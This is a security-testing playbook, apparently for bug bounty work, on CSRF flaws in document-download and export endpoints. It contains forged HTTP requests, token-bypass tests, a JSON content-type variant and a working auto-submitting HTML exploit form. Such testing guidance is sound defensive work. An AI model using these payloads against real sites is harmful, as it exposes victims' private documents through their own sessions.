# CSRF — Private or Password-Protected Resource Access Bypass

Resource-access endpoints lacking CSRF protection let attacker forge requests using victim's authenticated session to access resources attacker doesn't own. Commonly appears in document downloads, file access, export triggers — endpoints devs may not treat as "state-changing" but that grant sensitive data access.

## Indicators

- POST endpoint accesses resource by `id` with no CSRF token
- Removing/altering any token present doesn't cause rejection
- Session cookies lack `SameSite=Strict` or `SameSite=Lax`
- Endpoint grants access to private, password-protected, or user-scoped content

## Exploitation Methodology

1. Authenticate as attacker, initiate target action while intercepting in Caido.
2. Identify POST endpoint, confirm absence of anti-CSRF token.
3. Inspect `Set-Cookie` — confirm `SameSite` absent or `None`.
4. Test: resend without cookie (should fail), with cookie but no CSRF token (if 200 = vulnerable).
5. Substitute victim's resource `id` (from enumeration or prior disclosure).
6. Build CSRF PoC with auto-submitting form.

## Examples

### Legitimate Request

```
POST /document_downloads/request_document_for_download HTTP/1.1
Cookie: session=<attacker_session>
Content-Type: application/x-www-form-urlencoded

id=11111
```

```
HTTP/1.1 200 OK
{"status": "success", "download_url": "/downloads/token/abc123"}
```

### Forged Request

```
POST /document_downloads/request_document_for_download HTTP/1.1
Cookie: session=<victim_session>   <!-- browser sends automatically -->
Content-Type: application/x-www-form-urlencoded

id=99999   <!-- victim's private document ID -->
```

### CSRF PoC HTML

```html
<html>
<title>Loading...</title>
<body>
  <form action="https://target.example.com/document_downloads/request_document_for_download" method="POST">
    <input type="hidden" name="id" value="99999" />
  </form>
  <script>document.forms[0].submit();</script>
</body>
</html>
```

### Testing Token Validation

```
POST /document_downloads/request_document_for_download HTTP/1.1
Cookie: session=<valid_session>
Content-Type: application/x-www-form-urlencoded

id=99999
# No token — 200 = not validated
```

Also test with invalid token:
```
id=99999&authenticity_token=INVALID_TOKEN_VALUE
```

### JSON Endpoint Variant

```
POST /api/documents/access HTTP/1.1
Cookie: session=<victim_session>
Content-Type: application/x-www-form-urlencoded

{"id": "99999"}
```

If server parses body regardless of content type → form-based CSRF applies.

## Validation

**CONFIRM:** Send forged POST without CSRF token, with valid session. 200 + action executed = unprotected.
**EXPLOIT:** Host PoC on attacker origin. Load in browser with victim session. Verify resource accessed.

## Key Takeaways

- Resource access initiation endpoints (downloads, exports, previews) frequently overlooked in CSRF review
- Always test: remove token entirely; send invalid; send empty — each represents different validation failure
- JSON content-type as CSRF guard is fragile — test downgraded content types
- **Severity: P2** — private/confidential data access
